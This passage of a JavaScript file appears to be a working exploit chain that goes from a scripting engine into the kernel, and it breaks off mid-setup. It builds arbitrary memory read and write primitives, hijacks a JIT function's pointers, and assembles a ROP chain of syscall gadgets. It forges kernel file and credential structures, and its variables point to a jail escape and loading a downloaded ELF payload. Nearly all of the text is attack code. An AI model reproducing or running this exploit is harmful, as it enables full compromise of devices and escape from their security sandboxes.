(function () {
  function rs(v) {
    return [(v % 4294967296) >>> 0, (v / 4294967296) >>> 0];
  }
  function h32(x) {
    var s = (x >>> 0).toString(16);
    while (s.length < 8) s = '0' + s;
    return s;
  }
  function lo32(v) {
    return (v % 4294967296) >>> 0;
  }
  function hi32(v) {
    return (v / 4294967296) >>> 0;
  }
  function pairStr(p) {
    return h32(p[0]) + ':' + h32(p[1]);
  }
  function pairOf(v) {
    return pairStr(rs(v));
  }
  function rw64(addr, val) {
    var a = rs(addr);
    var v = rs(val);
    var idx = s3Put64(bVecAddr[0], bVecAddr[1], a[0], a[1]);
    if (idx < 0) return 0;
    bView[0] = v[0] & 255;
    bView[1] = (v[0] >>> 8) & 255;
    bView[2] = (v[0] >>> 16) & 255;
    bView[3] = (v[0] >>> 24) & 255;
    bView[4] = v[1] & 255;
    bView[5] = (v[1] >>> 8) & 255;
    bView[6] = (v[1] >>> 16) & 255;
    bView[7] = (v[1] >>> 24) & 255;
    return 1;
  }
  function rp64(addr) {
    var a = rs(addr);
    var idx = s3Put64(bVecAddr[0], bVecAddr[1], a[0], a[1]);
    if (idx < 0) return [0, 0];
    var lo = (bView[0] | (bView[1] << 8) | (bView[2] << 16) | (bView[3] << 24)) >>> 0;
    var hi = (bView[4] | (bView[5] << 8) | (bView[6] << 16) | (bView[7] << 24)) >>> 0;
    return [lo, hi];
  }
  function rr64(addr) {
    var p = rp64(addr);
    return p[1] * 4294967296 + p[0];
  }
  try {
    var jf = fIfCos.jf;
    var nx = fIfCos.nx;
    var scopeAddr = jf + 0x10;
    var exeAddr = jf + 0x18;
    var origScope = rr64(scopeAddr);
    var origExe = rr64(exeAddr);
    var vm = rr64(origScope + 0x38);
    var M = fModVal;
    var gb = M + 0x3352240;
    var g393 = rr64(gb + 393 * 8);
    var g664 = rr64(gb + 664 * 8);
    var g669 = rr64(gb + 669 * 8);
    var g15 = rr64(gb + 15 * 8);
    var w18 = rr64(nx + 0x18);
    var G1 = g669 + 0x1b;
    var POP_RCX = g669 + 0x47;
    var RAXG = w18 + 21452;
    var RAXG2 = w18 + 21454;
    var POP_RSI = w18 + 21456;
    var W4 = w18 - 127187;
    var STORE = w18 - 149987;
    var SYSCALL = g15 + 7;
    var acc2Val = sr2AddrVal(acc2[0], acc2[1]);
    var bfProbe = acc2Val + probeHit;
    var jfLo = lo32(jf);
    var jfHi = hi32(jf);
    var match0 = 0;
    try {
      probeArr[1] = Math.cos;
      var pv0 = rp64(bfProbe + 8);
      match0 = pv0[1] === jfHi && pv0[0] === jfLo ? 1 : 0;
      probeArr[1] = testView;
    } catch (eP0) {}
    sb(
      'KRECON_DQ115_0',
      'ver=115o|match=' + match0 + '|jf=' + fHex64(jf) + '|w18=' + fHex64(w18) +
        '|vm=' + fHex64(vm) + '|g664=' + fHex64(g664) + '|g393=' + fHex64(g393),
    );

    var page = fLJS0 - (fLJS0 % 4096);
    var UC = page + 0x600;
    var env = page + 0xb00;
    var E = page + 0xb60;
    var SSP = page + 0xba0;
    var RES = page + 0xf00;
    var SCR = page + 0xf08;
    var v9 = rr64(vm + 0x9ce0);
    sb('KRECON_DQ115_PRE', 'page=' + pairOf(page) + '|v9=' + pairOf(v9));

    var bvIdx = sr2AddrVal(bVecAddr[0], bVecAddr[1]) - p3Val;
    var fndT = new Float64Array(4);
    var fldLo = new Float64Array(16);
    var fldHi = new Float64Array(16);
    var scanLo = v9 - 0x8000;
    scanLo = scanLo - (scanLo % 8);
    var scanN = 0xa000 / 8;
    var MARK = 0x1234abcd;
    var candD = new Float64Array(3);
    candD[0] = 0x28;
    candD[1] = 0x30;
    candD[2] = 0x38;
    function trig(x) {
      return Math.cos(x);
    }
    trig(0.25);
    trig(0.5);
    trig(0.75);

    function wq(addr, val) {
      var alo = (addr % 4294967296) >>> 0;
      var ahi = (addr / 4294967296) >>> 0;
      var vlo = (val % 4294967296) >>> 0;
      var vhi = (val / 4294967296) >>> 0;
      var idx = s3Put64(bVecAddr[0], bVecAddr[1], alo, ahi);
      if (idx < 0) return 0;
      bView[0] = vlo & 255;
      bView[1] = (vlo >>> 8) & 255;
      bView[2] = (vlo >>> 16) & 255;
      bView[3] = (vlo >>> 24) & 255;
      bView[4] = vhi & 255;
      bView[5] = (vhi >>> 8) & 255;
      bView[6] = (vhi >>> 16) & 255;
      bView[7] = (vhi >>> 24) & 255;
      return 1;
    }
    function wqh(addr, vlo, vhi) {
      var alo = (addr % 4294967296) >>> 0;
      var ahi = (addr / 4294967296) >>> 0;
      var idx = s3Put64(bVecAddr[0], bVecAddr[1], alo, ahi);
      if (idx < 0) return 0;
      bView[0] = vlo & 255;
      bView[1] = (vlo >>> 8) & 255;
      bView[2] = (vlo >>> 16) & 255;
      bView[3] = (vlo >>> 24) & 255;
      bView[4] = vhi & 255;
      bView[5] = (vhi >>> 8) & 255;
      bView[6] = (vhi >>> 16) & 255;
      bView[7] = (vhi >>> 24) & 255;
      return 1;
    }
    function w32(addr, val) {
      var alo = (addr % 4294967296) >>> 0;
      var ahi = (addr / 4294967296) >>> 0;
      var idx = s3Put64(bVecAddr[0], bVecAddr[1], alo, ahi);
      if (idx < 0) return 0;
      bView[0] = val & 255;
      bView[1] = (val >>> 8) & 255;
      bView[2] = (val >>> 16) & 255;
      bView[3] = (val >>> 24) & 255;
      return 1;
    }
    var R_LO = 0, R_HI = 0;
    function rq(addr) {
      var alo = (addr % 4294967296) >>> 0;
      var ahi = (addr / 4294967296) >>> 0;
      var idx = s3Put64(bVecAddr[0], bVecAddr[1], alo, ahi);
      if (idx < 0) {
        R_LO = 0;
        R_HI = 0;
        return;
      }
      R_LO = (bView[0] | (bView[1] << 8) | (bView[2] << 16) | (bView[3] << 24)) >>> 0;
      R_HI = (bView[4] | (bView[5] << 8) | (bView[6] << 16) | (bView[7] << 24)) >>> 0;
    }
    var SLO = 0, SHI = 0;
    function split(v) {
      if (v < 0) {
        SLO = (v % 4294967296) >>> 0;
        SHI = 4294967295;
      } else {
        SLO = (v % 4294967296) >>> 0;
        SHI = (v / 4294967296) >>> 0;
      }
    }

    var xoff = new Float64Array(19);
    var sv = new Float64Array(19);
    var xo = [0x58, 0x5C, 0x60, 0x64, 0x68, 0x6C, 0x70, 0x74, 0x78, 0x7C, 0x80, 0x84, 0x90, 0xF0, 0xF4, 0x108, 0x10C, 0xC8, 0xCC];
    var i0;
    for (i0 = 0; i0 < 19; i0++) xoff[i0] = UC + xo[i0];
    sv[13] = lo32(RAXG);
    sv[14] = hi32(RAXG);
    sv[15] = lo32(SSP);
    sv[16] = hi32(SSP);
    sv[17] = 2;
    sv[18] = 0xfffe0000;
    var sv13lo = sv[13], sv13hi = sv[14], sv15lo = sv[15], sv15hi = sv[16];
    var jxCreateFd = 0, jxAliasFd = 0, jxRx = 0, jxRw = 0, fcallStack = 0;

    var cal = 0, built = 0, T = 0, meta = 0, pb = 0, nl = 0, cbmV = 0;

    function kcall2(n, a0, a1, a2, a3, a4, a5) {
      var hk, addr, alo, ahi, lo32v, hi32v, hcnt, fcnt, f, cd, cl, ct, T0, raddr, ralo, rahi, lo32r, hi32r, i2, Rb;
      var phase = cal ? 1 : 0;
      for (;;) {
        if (phase === 1) {
          if (!built) {
            wq(page + 0x58, UC);
            wq(page + 0x60, RAXG);
            wq(page + 0x68, 0);
            wqh(page + 0x70, 0, 0xfffe0000);
            wq(page + 0x78, 0);
            wq(page + 0x80, SYSCALL);
            wq(page + 0x88, POP_RCX);
            for (i2 = 0; i2 < 19; i2++) {
              Rb = 0x90 + i2 * 0x40;
              wq(page + Rb + 8, POP_RSI);
              wq(page + Rb + 0x10, xoff[i2] - 0x9cf0);
              wq(page + Rb + 0x18, page + Rb + 0x30);
              wq(page + Rb + 0x20, W4);
              wq(page + Rb + 0x28, 0);
              wq(page + Rb + 0x30, 0);
              wq(page + Rb + 0x38, i2 < 18 ? POP_RCX : RAXG2);
              if (i2 >= 13) wq(page + Rb, sv[i2]);
            }
            wq(page + 0x550, 0x1a1);
            wq(page + 0x558, 0);
            wq(page + 0x560, 0);
            wq(page + 0x568, RAXG);
            wq(page + 0x570, 0);
            wq(page + 0x578, 0);
            wq(page + 0x580, 0);
            wq(page + 0x588, SYSCALL);
            wq(page + 0x590, g393);
            wq(page + 0xb00, G1);
            wq(page + 0xb08, 0x1a5);
            wq(page + 0xb10, page + 0x50);
            wq(page + 0xb18, 0);
            wq(page + 0xb20, meta);
            wq(page + 0xb28, pb);
            wq(page + 0xb30, 0);
            wq(page + 0xb38, vm);
            wq(page + 0xb40, 0x1f800000037f);
            wq(page + 0xb48, 0);
            wq(page + 0xb88, g664);
            wq(page + 0xba0, 0);
            wq(page + 0xba8, RES);
            wq(page + 0xbb0, 0);
            wq(page + 0xbb8, SYSCALL);
            wq(page + 0xbc0, STORE);
            wq(page + 0xbc8, 0);
            wq(page + 0xbd0, 0);
            wqh(page + 0xbd8, 0, 0xfffe0000);
            wqh(page + 0xbe0, 2, 0xfffe0000);
            wq(page + 0xbe8, 0);
            wq(page + 0xbf0, POP_RSI);
            wq(page + 0xbf8, SCR - 0x9cf0);
            wq(page + 0xc00, T);
            wq(page + 0xc08, W4);
            wq(page + 0xf00, 0);
            built = 1;
          }
          split(a0);
          w32(page + 0x90, SLO);
          w32(page + 0xd0, SHI);
          split(a1);
          w32(page + 0x110, SLO);
          w32(page + 0x150, SHI);
          split(a2);
          w32(page + 0x190, SLO);
          w32(page + 0x1d0, SHI);
          split(a3);
          w32(page + 0x210, SLO);
          w32(page + 0x250, SHI);
          split(a4);
          w32(page + 0x290, SLO);
          w32(page + 0x2d0, SHI);
          split(a5);
          w32(page + 0x310, SLO);
          w32(page + 0x350, SHI);
          w32(page + 0x390, n);
          w32(page + 0x3d0, sv13lo);
          w32(page + 0x410, sv13hi);
          w32(page + 0x450, sv15lo);
          w32(page + 0x490, sv15hi);
          wq(scopeAddr, origScope);
          wq(scopeAddr, env);
          wq(exeAddr, E);
        }
        var t = trig(MARK);
        if (phase === 0) {
          hcnt = 0;
          fcnt = 0;
          for (hk = 0; hk < scanN; hk++) {
            addr = scanLo + hk * 8;
            alo = (addr % 4294967296) >>> 0;
            ahi = (addr / 4294967296) >>> 0;
            lensView[bvIdx] = alo & 255;
            lensView[bvIdx + 1] = (alo >>> 8) & 255;
            lensView[bvIdx + 2] = (alo >>> 16) & 255;
            lensView[bvIdx + 3] = (alo >>> 24) & 255;
            lensView[bvIdx + 4] = ahi & 255;
            lensView[bvIdx + 5] = (ahi >>> 8) & 255;
            lensView[bvIdx + 6] = (ahi >>> 16) & 255;
            lensView[bvIdx + 7] = (ahi >>> 24) & 255;
            lo32v = (bView[0] | (bView[1] << 8) | (bView[2] << 16) | (bView[3] << 24)) >>> 0;
            hi32v = (bView[4] | (bView[5] << 8) | (bView[6] << 16) | (bView[7] << 24)) >>> 0;
            if (lo32v === 0x1234abcd && hi32v === 0xfffe0000) {
              hcnt++;
              for (cd = 0; cd < 3; cd++) {
                T0 = addr + candD[cd];
                raddr = T0 + 8;
                ralo = (raddr % 4294967296) >>> 0;
                rahi = (raddr / 4294967296) >>> 0;
                lensView[bvIdx] = ralo & 255;
                lensView[bvIdx + 1] = (ralo >>> 8) & 255;
                lensView[bvIdx + 2] = (ralo >>> 16) & 255;
                lensView[bvIdx + 3] = (ralo >>> 24) & 255;
                lensView[bvIdx + 4] = rahi & 255;
                lensView[bvIdx + 5] = (rahi >>> 8) & 255;
                lensView[bvIdx + 6] = (rahi >>> 16) & 255;
                lensView[bvIdx + 7] = (rahi >>> 24) & 255;
                lo32r = (bView[0] | (bView[1] << 8) | (bView[2] << 16) | (bView[3] << 24)) >>> 0;
                hi32r = (bView[4] | (bView[5] << 8) | (bView[6] << 16) | (bView[7] << 24)) >>> 0;
                if (hi32r === 8) {
                  raddr = T0 + 0x18;
                  ralo = (raddr % 4294967296) >>> 0;
                  rahi = (raddr / 4294967296) >>> 0;
                  lensView[bvIdx] = ralo & 255;
                  lensView[bvIdx + 1] = (ralo >>> 8) & 255;
                  lensView[bvIdx + 2] = (ralo >>> 16) & 255;
                  lensView[bvIdx + 3] = (ralo >>> 24) & 255;
                  lensView[bvIdx + 4] = rahi & 255;
                  lensView[bvIdx + 5] = (rahi >>> 8) & 255;
                  lensView[bvIdx + 6] = (rahi >>> 16) & 255;
                  lensView[bvIdx + 7] = (rahi >>> 24) & 255;
                  lo32r = (bView[0] | (bView[1] << 8) | (bView[2] << 16) | (bView[3] << 24)) >>> 0;
                  hi32r = (bView[4] | (bView[5] << 8) | (bView[6] << 16) | (bView[7] << 24)) >>> 0;
                  if (lo32r === jfLo && hi32r === jfHi) {
                    if (fcnt < 4) {
                      fndT[fcnt] = T0;
                      for (f = 0; f < 4; f++) {
                        raddr = T0 + f * 8;
                        ralo = (raddr % 4294967296) >>> 0;
                        rahi = (raddr / 4294967296) >>> 0;
                        lensView[bvIdx] = ralo & 255;
                        lensView[bvIdx + 1] = (ralo >>> 8) & 255;
                        lensView[bvIdx + 2] = (ralo >>> 16) & 255;
                        lensView[bvIdx + 3] = (ralo >>> 24) & 255;
                        lensView[bvIdx + 4] = rahi & 255;
                        lensView[bvIdx + 5] = (rahi >>> 8) & 255;
                        lensView[bvIdx + 6] = (rahi >>> 16) & 255;
                        lensView[bvIdx + 7] = (rahi >>> 24) & 255;
                        lo32r = (bView[0] | (bView[1] << 8) | (bView[2] << 16) | (bView[3] << 24)) >>> 0;
                        hi32r = (bView[4] | (bView[5] << 8) | (bView[6] << 16) | (bView[7] << 24)) >>> 0;
                        fldLo[fcnt * 4 + f] = lo32r;
                        fldHi[fcnt * 4 + f] = hi32r;
                      }
                    }
                    fcnt++;
                  }
                }
              }
            }
          }
          T = fcnt > 0 ? fndT[0] : 0;
          rq(T);
          var cc = R_LO + R_HI * 4294967296;
          rq(cc + 0x10);
          var cb = R_LO + R_HI * 4294967296;
          rq(cb + 0xb8);
          meta = R_LO + R_HI * 4294967296;
          rq(cb + 0x50);
          pb = R_LO + R_HI * 4294967296;
          rq(cb + 0x14);
          nl = R_LO;
          rq(cb + 0x48);
          cbmV = R_LO === lo32(vm) && R_HI === hi32(vm) ? 1 : 0;
          cal = 1;
          sb(
            'KRECON_DQ115_TF',
            'hits=' + hcnt + '|frames=' + fcnt + '|T=' + fHex64(T) + '|cc=' + fHex64(cc) + '|cb=' + fHex64(cb) +
              '|meta=' + fHex64(meta) + '|pb=' + fHex64(pb) + '|nl=' + h32(nl) + '|cbmV=' + cbmV,
          );
          phase = 1;
          continue;
        }
        break;
      }
      wq(scopeAddr, origScope);
      wq(exeAddr, origExe);
      rq(page + 0xf00);
    }

    var reqB = new Float64Array(4096 * 8);
    var resB = new Float64Array(4096 * 2);
    var nReq = 0;
    function req(n, a0, a1, a2, a3, a4, a5) {
      var b = nReq * 8;
      reqB[b] = n; reqB[b + 1] = a0; reqB[b + 2] = a1; reqB[b + 3] = a2;
      reqB[b + 4] = a3; reqB[b + 5] = a4; reqB[b + 6] = a5;
      nReq++;
    }
    function runReqs() {
      for (var ri = 0; ri < nReq; ri++) {
        var b = ri * 8;
        kcall2(reqB[b], reqB[b + 1], reqB[b + 2], reqB[b + 3], reqB[b + 4], reqB[b + 5], reqB[b + 6]);
        resB[ri * 2] = R_LO;
        resB[ri * 2 + 1] = R_HI;
      }
      nReq = 0;
    }
    function numAt(i) { return resB[i * 2 + 1] * 4294967296 + resB[i * 2]; }
    function pstr(i) { return h32(resB[i * 2 + 1]) + ':' + h32(resB[i * 2]); }
    function setCmd(srcVa, dstVa2, len) {
      w32(mapAddr + 0x08, srcVa % 4294967296);
      w32(mapAddr + 0x0C, Math.floor(srcVa / 4294967296));
      w32(mapAddr + 0x10, dstVa2 % 4294967296);
      w32(mapAddr + 0x14, Math.floor(dstVa2 / 4294967296));
      w32(mapAddr + 0x18, len);
    }
    function chunkOff(i) {
      return i < 4 ? i * 0x1000 : (0x4000 + (i - 4) * 0x4000);
    }
    var ALO = 0, AHI = 0;
    function add64(lo, hi, off) {
      var nlo = lo + off;
      if (nlo >= 4294967296) { ALO = (nlo - 4294967296) >>> 0; AHI = (hi + 1) >>> 0; }
      else { ALO = nlo >>> 0; AHI = hi >>> 0; }
    }
    function sub64(lo, hi, off) {
      if (lo >= off) { ALO = (lo - off) >>> 0; AHI = hi >>> 0; }
      else { ALO = (lo + 4294967296 - off) >>> 0; AHI = (hi - 1) >>> 0; }
    }
    function dec32(r) {
      return (r & 0x40000) !== 0 ? (r >>> 0) : ((r + 1) >>> 0);
    }
    function decPtrLow(r) {
      var w = dec32(r);
      if ((r & 0x40000) !== 0 && (r & 0x3ffff) === 0x3ffff) w = (r + 1) >>> 0;
      return w;
    }
    function decHigh3(r, p3) {
      if ((r & 0x40000) !== 0 && (r & 0x3ffff) === 0x3ffff) {
        return ((r & 0xff) === p3) ? (r >>> 0) : ((r + 1) >>> 0);
      }
      return dec32(r);
    }

    function joinHi(h3) {
      return (((0xff << 24) | (((h3 >>> 24) & 255) << 16) | (((h3 >>> 16) & 255) << 8) | ((h3 >>> 8) & 255)) >>> 0);
    }
    function prepRead(tLo2, tHi2) {
      sub64(tLo2, tHi2, 0x24);
      w32(bufVa, ALO);
      w32(bufVa + 4, AHI);
      setCmd(bufVa, victimVa + chunkOff(entI[activeJ]) + entOff[activeJ], 8);
      req(54, gcFd, 0xC0108102, subVa, 0, 0, 0);
      req(240, tsVa, 0, 0, 0, 0, 0);
      req(92, hitFd, 3, 0, 0, 0, 0);
    }
    function buildFake(tLo2, tHi2, len) {
      var fbase = stage + 0x12000;
      var i;
      for (i = 0; i < 256; i++) w32(fbase + i * 4, 0);
      add64(bufLo, bufHi, 0x200);
      var fpl = ALO, fph = AHI;
      w32(fbase + 0x00, fpl); w32(fbase + 0x04, fph);
      w32(fbase + 0x08, opsLo); w32(fbase + 0x0C, opsHi);
      w32(fbase + 0x10, fcredLo); w32(fbase + 0x14, fcredHi);
      w32(fbase + 0x20, 3); w32(fbase + 0x24, 3); w32(fbase + 0x28, 1);
      var p = fbase + 0x200;
      w32(p + 0x00, len); w32(p + 0x04, len); w32(p + 0x08, 0); w32(p + 0x0C, 0x4000);
      w32(p + 0x10, tLo2); w32(p + 0x14, tHi2);
      w32(p + 0xE0, fpl); w32(p + 0xE4, fph);
      w32(p + 0xE8, pairLo); w32(p + 0xEC, pairHi);
      w32(p + 0xF0, 0); w32(p + 0xF4, 0);
      w32(p + 0xF8, 1); w32(p + 0xFC, 0);
    }
    function add64p(aLo, aHi, bLo, bHi) {
      var nlo = aLo + bLo;
      if (nlo >= 4294967296) { BLO = (nlo - 4294967296) >>> 0; BHI = (aHi + bHi + 1) >>> 0; }
      else { BLO = nlo >>> 0; BHI = (aHi + bHi) >>> 0; }
    }
    function sub64p(aLo, aHi, bLo, bHi) {
      if (aLo >= bLo) { BLO = (aLo - bLo) >>> 0; BHI = (aHi - bHi) >>> 0; }
      else { BLO = (aLo + 4294967296 - bLo) >>> 0; BHI = (aHi - bHi - 1) >>> 0; }
    }
    function qFakeRead(tLo2, tHi2, len, dstOff) {
      buildFake(tLo2, tHi2, len);
      w32(bufVa, bufLo); w32(bufVa + 4, bufHi);
      setCmd(bufVa, victimVa + chunkOff(entI[activeJ]) + entOff[activeJ], 8);
      req(4, wfd, stage + 0x12000, 0x400);
      req(54, gcFd, 0xC0108102, subVa, 0, 0, 0);
      req(240, tsVa, 0, 0, 0, 0, 0);
      req(3, hitFd, stage + dstOff, len);
      req(3, rfd, stage + 0x13000, 0x400);
    }
    function qFakeWrite(tLo2, tHi2, len, srcOff) {
      buildFake(tLo2, tHi2, len);
      w32(stage + 0x12200, 0);
      w32(stage + 0x12204, 0);
      w32(bufVa, bufLo); w32(bufVa + 4, bufHi);
      setCmd(bufVa, victimVa + chunkOff(entI[activeJ]) + entOff[activeJ], 8);
      req(4, wfd, stage + 0x12000, 0x400);
      req(54, gcFd, 0xC0108102, subVa, 0, 0, 0);
      req(240, tsVa, 0, 0, 0, 0, 0);
      req(4, hitFd, stage + srcOff, len);
      req(3, rfd, stage + 0x13000, 0x400);
    }
    var stage = 0, shmFd = 0, gva = 0, gcFd = 0, mapAddr = 0, mapOff = 0, mapWant = 0;
    var subVa = 0, dstVa = 0, tsVa = 0, ibdVa = 0, bufVa = 0, pathVa = 0;
    var victimFd = 0, victimVa = 0, wi = 0, scanI = 0, mlLo = 0, mlHi = 0;
    var totalPay = 0, totalPtr = 0, payChunks = 0, ptrChunks = 0, nzChunks = 0;
    var sampleChunk = -1, sampleOff = -1, sampleq0lo = 0, sampleq0hi = 0;
    var entI = new Float64Array(24), entOff = new Float64Array(24), entLo = new Float64Array(24), entHi = new Float64Array(24);
    var entN = 0;
    var candE = new Float64Array(256), candFd = new Float64Array(256), candVal = new Float64Array(256);
    var hitP = new Float64Array(24), rdRaw = new Float64Array(16), rdOff = new Float64Array(5);
    rdOff[0] = 0; rdOff[1] = 4; rdOff[2] = 0xc; rdOff[3] = 7; rdOff[4] = 0xa;
    var K = 0, fj = 0, nCand = 0, hitIdx = -1, hitVal = 0, hitFd = -1, nHitP = 0, activeJ = 0, testPos = 0, foundAct = 0, rj = 0;
    var dupFirst = 0, dupLast = 0, dupExtra = 0, prefIdx = -1, prefVal = 0;
    var fopsLo = 0, fopsHi = 0, fdataLo = 0, fdataHi = 0, fcredLo = 0, fcredHi = 0;
    var rdIdx = 0, st = 0, done = 0, guard = 0, fi = 0, di = 0, so = 0;
    var tgtOff = 0, tgtFd = 0, rfd = 0, wfd = 0, sigFd = -1, pid = 0, pipeFdsVa = 0, pFpLo = 0, pFpHi = 0;
    var pipeLo = 0, pipeHi = 0, peerLo = 0, peerHi = 0, bufLo = 0, bufHi = 0, opsLo = 0, opsHi = 0, pairLo = 0, pairHi = 0;
    var rdA = 0, rdB = 0, rdC = 0, rdD = 0, rdE = 0, rdF = 0, rdG = 0, rdH = 0, hiWordTmp = 0, hiRawTmp = 0;
    var prStep = 0, prRaw = new Float64Array(12), sigLo = 0, sigHi = 0, procLo = 0, procHi = 0;
    var vmLo = 0, vmHi = 0, dmLo = 0, dmHi = 0, pml4Lo = 0, pml4Hi = 0, slideLo = 0, slideHi = 0, secLo = 0, secHi = 0;
    var idx4 = 0, idx3 = 0, idx2 = 0, idx1 = 0, ps2m = 0, e2Lo = 0, e2Hi = 0, e1Lo = 0, e1Hi = 0;
    var physLo = 0, physHi = 0, secPageGpuOff = 0, copyVa = 0, gvmLo = 0, gvmHi = 0, gvmQ38Lo = 0, gvmQ38Hi = 0;
    var idx39 = 0, idx30 = 0, idx21 = 0, idx64k = 0, idx8k = 0;
    var p30Lo = 0, p30Hi = 0, leafTblVaLo = 0, leafTblVaHi = 0, leaf64Lo = 0, leaf64Hi = 0, leaf8kLo = 0, leaf8kHi = 0;
    var leafAddrLo = 0, leafAddrHi = 0, newLeafLo = 0, newLeafHi = 0, oldLeafLo = 0, oldLeafHi = 0;
    var sfF0Lo = 0, sfF0Hi = 0;
    var fillLastFd = -1;
    var escAllprocLo = 0, escAllprocHi = 0, escRootLo = 0, escRootHi = 0, escDynLo = 0, escDynHi = 0;
    var escDynO0Lo = 0, escDynO0Hi = 0, escDynO1Lo = 0, escDynO1Hi = 0;
    var escOurFdLo = 0, escOurFdHi = 0, escCdirLo = 0, escCdirHi = 0, escRdirLo = 0, escRdirHi = 0, escJdirLo = 0, escJdirHi = 0;
    var escShProcLo = 0, escShProcHi = 0, escShFdLo = 0, escShFdHi = 0, escShCdirLo = 0, escShCdirHi = 0, escShRdirLo = 0, escShRdirHi = 0, escShJdirLo = 0, escShJdirHi = 0;
    var escProcLo = 0, escProcHi = 0, escNextLo = 0, escNextHi = 0, escCnt = 0;
    var sfFlagsLo = 0, sfFlagsHi = 0;
    var BLO = 0, BHI = 0;
    var q115PfdLo = 0, q115PfdHi = 0, q115FilesLo = 0, q115FilesHi = 0;
    var q115Pipe0 = 0, q115Pipe1 = 0, q115KpipeLo = 0, q115KpipeHi = 0;
    var q115MasterFd = 0, q115VictimFd = 0, q115MasterObjLo = 0, q115MasterObjHi = 0, q115VictimObjLo = 0, q115VictimObjHi = 0;
    var q115MasterCnt = 0, q115VictimCnt = 0, q115MasterPcbLo = 0, q115MasterPcbHi = 0, q115VictimPcbLo = 0, q115VictimPcbHi = 0;
    var q115MasterInpLo = 0, q115MasterInpHi = 0, q115VictimInpLo = 0, q115VictimInpHi = 0;
    var q115OldInpLo = 0, q115OldInpHi = 0, q115OldTclass = 0;
    var q115SdkLo = 0, q115SdkHi = 0, q115Sdk2Lo = 0, q115Sdk2Hi = 0;
    var q115CredLo = 0, q115CredHi = 0, q115PatchByte = 0x23, q115SdkVer = 0, q115ObjRv = 0;
    var q115DynCtxLo = 0, q115DynCtxHi = 0, q115ModLo = 0, q115ModHi = 0, q115NextLo = 0, q115NextHi = 0;
    var q115PathLo = 0, q115PathHi = 0, q115ModCnt = 0, q115ModHnd = 0, q115LkBaseLo = 0, q115LkBaseHi = 0, q115LkDynLo = 0, q115LkDynHi = 0;
    var q115SymtabLo = 0, q115SymtabHi = 0, q115SymtabSz = 0, q115StrtabLo = 0, q115StrtabHi = 0, q115StrtabSz = 0;
    var q115ScanOff = 0, q115ScanLen = 0, q115RdLen = 0, q115NidOff = -1, q115SymValLo = 0, q115SymValHi = 0;
    var q115GetpidLo = 0, q115GetpidHi = 0, q115Getpid = 0;
    var q115BigJx = 0, q115BigAlias = 0, q115Rwx = 0, q115FSJx = 0, q115FSAlias = 0, q115FSRx = 0, q115FSRw = 0, q115ElfBase = 0, q115StackBase = 0, q115StackTop = 0, q115ElfEntry = 0;
    var q115Raw = null, q115Img = null, q115Xhr = null, q115Xi = 0;
    var q115Phoff = 0, q115Shoff = 0, q115EntryOff = 0, q115Phent = 0, q115Phnum = 0, q115Shent = 0, q115Shnum = 0;
    var q115MinVa = 0, q115MinPage = 0, q115Bias = 0, q115Off = 0, q115Va = 0, q115Mem = 0, q115Fsz = 0, q115Dst = 0, q115I = 0, q115J = 0;
    var q115S = 0, q115P = 0, q115Ro = 0, q115Rsz = 0, q115Rp = 0, q115Roff = 0, q115Rinfo = 0, q115Ralo = 0, q115Rahi = 0, q115Add = 0, q115Rval = 0;
    var q115Retry = 0;
    var q115ElfDst = 0, q115StubAddr = 0, q115Ovr1 = 0, q115Ovr2 = 0;
    var q115ILo = 0, q115IHi = 0, q115MgLo = 0, q115MgHi = 0, q115RlLo = 0, q115RlHi = 0, q115RlWant = 0, q115RlOk = 0;
    function q115U16(a, o) { return a[o] | (a[o + 1] << 8); }
    function q115U32(a, o) { return (a[o] | (a[o + 1] << 8) | (a[o + 2] << 16) | (a[o + 3] << 24)) >>> 0; }
    function q115U64(a, o) { return q115U32(a, o) + q115U32(a, o + 4) * 4294967296; }
    function q115W64(a, o, lo, hi) {
      a[o] = lo & 255; a[o + 1] = (lo >>> 8) & 255; a[o + 2] = (lo >>> 16) & 255; a[o + 3] = (lo >>> 24) & 255;
      a[o + 4] = hi & 255; a[o + 5] = (hi >>> 8) & 255; a[o + 6] = (hi >>> 16) & 255; a[o + 7] = (hi >>> 24) & 255;
    }
    function memChunkStr(addr, len) {
      var s = '', i, b, lo, hi;
      for (i = 0; i < len; i += 8) {
        rq(addr + i);
        lo = R_LO; hi = R_HI;
        for (b = 0; b < 4; b++) s += String.fromCharCode((lo >>> (b * 8)) & 255);
        for (b = 0; b < 4; b++) s += String.fromCharCode((hi >>> (b * 8)) & 255);
      }
      return s.slice(0, len);
    }

    function q115ChainAt(addr) {
      wq(addr, RAXG);
      wq(addr + 0x08, 0);
      w32(addr + 0x10, 0); w32(addr + 0x14, 0xfffe0000);
      wq(addr + 0x18, 0);
      wq(addr + 0x20, POP_RSI);
      wq(addr + 0x28, SCR - 0x9cf0);
      wq(addr + 0x30, T);
      wq(addr + 0x38, W4);
    }
    function q115StubW(addr) {
      wqh(addr, 0x7788b848, 0x33445566);
      wqh(addr + 8, 0x89481122, 0x9090c307);
    }

    for (guard = 0; guard < 2000; guard++) {
      nReq = 0;
      switch (st) {
        case 0:
          req(477, 0, 0x20000, 3, 0x1002, -1, 0);
          req(482, 1, 0x202, 0x1ff, 0, 0, 0);
          st = 1;
          break;
        case 1:
          stage = numAt(0);
          shmFd = numAt(1);
          sb('KRECON_DQ115_S0', 'stage=' + pstr(0) + '|shmFd=' + shmFd);
          req(480, shmFd, 0x10000, 0, 0, 0, 0);
          st = 2;
          break;
        case 2:
          req(477, 0, 0x10000, 0x11, 0x2, shmFd, 0);
          st = 3;
          break;
        case 3:
          gva = numAt(0);
          req(203, gva, 0x10000, 0, 0, 0, 0);
          st = 4;
          break;
        case 4:
          req(74, gva, 0x10000, 0x13, 0, 0, 0);
          st = 5;
          break;
        case 5:
          mapOff = 0x14000 + ((0x4000 - (stage % 0x4000)) % 0x4000);
          mapWant = stage + mapOff;
          pathVa = stage + 0x1f000;
          w32(pathVa, 0x7665642f);
          w32(pathVa + 4, 0x0063672f);
          req(5, pathVa, 2, 0, 0, 0, 0);
          st = 6;
          break;
        case 6:
          gcFd = numAt(0);
          sb('KRECON_DQ115_SETUP', 'stage=' + pairOf(stage) + '|shmFd=' + shmFd + '|gva=' + pairOf(gva) + '|gcFd=' + gcFd + '|mapWant=' + pairOf(mapWant) + '|mapOff=' + h32(mapOff));
          req(477, mapWant, 0x4000, 0x33, 0x11, shmFd, 0);
          st = 7;
          break;
        case 7:
          mapAddr = numAt(0);
          sb('KRECON_DQ115_MAP', 'map=' + pstr(0) + '|want=' + pairOf(mapWant));
          subVa = mapAddr + 0x100;
          tsVa = mapAddr + 0x140;
          ibdVa = mapAddr + 0x80;
          bufVa = mapAddr + 0x1000;
          dstVa = mapAddr + 0x1200;
